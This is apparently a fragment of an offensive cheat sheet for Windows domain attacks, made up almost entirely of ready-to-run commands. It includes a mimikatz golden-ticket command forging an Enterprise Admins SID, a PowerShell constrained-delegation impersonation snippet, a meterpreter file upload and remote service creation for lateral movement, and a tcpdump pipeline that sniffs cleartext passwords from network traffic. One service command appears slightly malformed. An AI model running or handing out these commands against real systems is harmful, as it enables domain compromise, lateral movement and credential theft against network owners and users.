

### SID Hopping:

`mimikatz.exe | kerberos::golden /user:<dc>$ /krbtgt:<krbtgt ntlm hash> /domain:<currentdomain> /sid:S-1-5-21-<currentSID> /sids:S-1-5-21-<newSID>-519 /ptt`


### Use constrained delegation

`# load the necessary assembly`
`$Null = [Reflection.Assembly]::LoadWithPartialName('System.IdentityModel')`
 
`# execute S4U2Self w/ WindowsIdentity to request a forwardable TGS for the specified user`
`$Ident = New-Object System.Security.Principal.WindowsIdentity @('Administrator@TESTLAB.LOCAL')`
 
`# actually impersonate the next context`
`$Context = $Ident.Impersonate()`
 
`# implicitly invoke S4U2Proxy with the specified action`
`ls \\PRIMARY.TESTLAB.LOCAL\C$`
 
`# undo the impersonation context`
`$Context.Undo()`

### Upload to another host via meterpreter:

`upload /path/to/local/file \\\\remotemachine.com\\C$\\Windows\\Temp\\Blah`

### Make a service remotely:

`sc \\remotemachine.com\ create <servicename> binpath= c:\windows\temp\binary.sys`

### Start service:

`sc \\remotemachine.com\ create start <servicename>  `

### Dump Cleartext Creds:
`tcpdump port http or port ftp or port smtp or port imap or port pop3 -l -A | egrep -i 'pass=|pwd=|log=|login=|user=|username=|pw=|passw=|passwd=|password=|pass:|user:|username:|password:|login:|pass |user ' --color=auto --line-buffered -B20
`
